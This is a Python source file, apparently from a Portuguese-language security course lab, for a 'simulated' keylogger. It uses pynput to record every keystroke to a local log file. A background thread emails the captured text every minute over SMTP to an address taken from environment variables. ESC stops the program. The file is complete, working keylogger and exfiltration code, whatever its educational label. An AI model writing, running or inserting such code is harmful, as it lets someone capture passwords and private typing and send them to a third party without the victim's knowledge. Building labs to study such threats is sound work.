import os
import smtplib
import threading
from email.message import EmailMessage
from pathlib import Path
from pynput import keyboard

BASE_DIR = Path(__file__).resolve().parent
LOG_PATH = BASE_DIR / "log_teclas.txt"
INTERVALO_ENVIO_SEGUNDOS = 60  # envia o log a cada 60s durante o teste

# Variáveis de ambiente (nunca coloque senhas reais no código!)
SMTP_HOST = os.getenv("SMTP_HOST", "smtp.gmail.com")
SMTP_PORT = int(os.getenv("SMTP_PORT", "587"))
EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM", "")
EMAIL_SENHA = os.getenv("EMAIL_SENHA", "")
EMAIL_DESTINO = os.getenv("EMAIL_DESTINO", "")

buffer_teclas = []
executando = True
lock = threading.Lock()


def registrar_log(texto: str) -> None:
    with LOG_PATH.open("a", encoding="utf-8") as f:
        f.write(texto)


def enviar_email(conteudo: str) -> None:
    if not (EMAIL_ORIGEM and EMAIL_SENHA and EMAIL_DESTINO):
        print("[AVISO] Variáveis de e-mail não configuradas; envio SMTP ignorado.")
        return

    msg = EmailMessage()
    msg["Subject"] = "[LAB DIO] Log Simulado de Keylogger"
    msg["From"] = EMAIL_ORIGEM
    msg["To"] = EMAIL_DESTINO
    msg.set_content(conteudo)

    try:
        with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=15) as server:
            server.starttls()
            server.login(EMAIL_ORIGEM, EMAIL_SENHA)
            server.send_message(msg)
        print("[+] Log enviado via SMTP com sucesso.")
    except Exception as e:
        print(f"[ERRO] Falha no envio SMTP: {e}")


def rotina_envio() -> None:
    while executando:
        threading.Event().wait(INTERVALO_ENVIO_SEGUNDOS)
        with lock:
            if not buffer_teclas:
                continue
            conteudo = "".join(buffer_teclas)
            buffer_teclas.clear()
        enviar_email(conteudo)


def ao_pressionar(tecla):
    global executando
    if tecla == keyboard.Key.esc:
        print("\n[!] Tecla ESC pressionada. Encerrando simulação...")
        executando = False
        return False

    try:
        texto = tecla.char
    except AttributeError:
        if tecla == keyboard.Key.space:
            texto = " "
        elif tecla == keyboard.Key.enter:
            texto = "\n"
        else:
            texto = f" [{tecla.name}] "

    if texto is not None:
        registrar_log(texto)
        with lock:
            buffer_teclas.append(texto)


if __name__ == "__main__":
    print(f"[*] Keylogger simulado iniciado. Gravando em: {LOG_PATH}")
    print("[*] Pressione ESC a qualquer momento para parar.")

    thread_smtp = threading.Thread(target=rotina_envio, daemon=True)
    thread_smtp.start()

    with keyboard.Listener(on_press=ao_pressionar) as listener:
        listener.join()
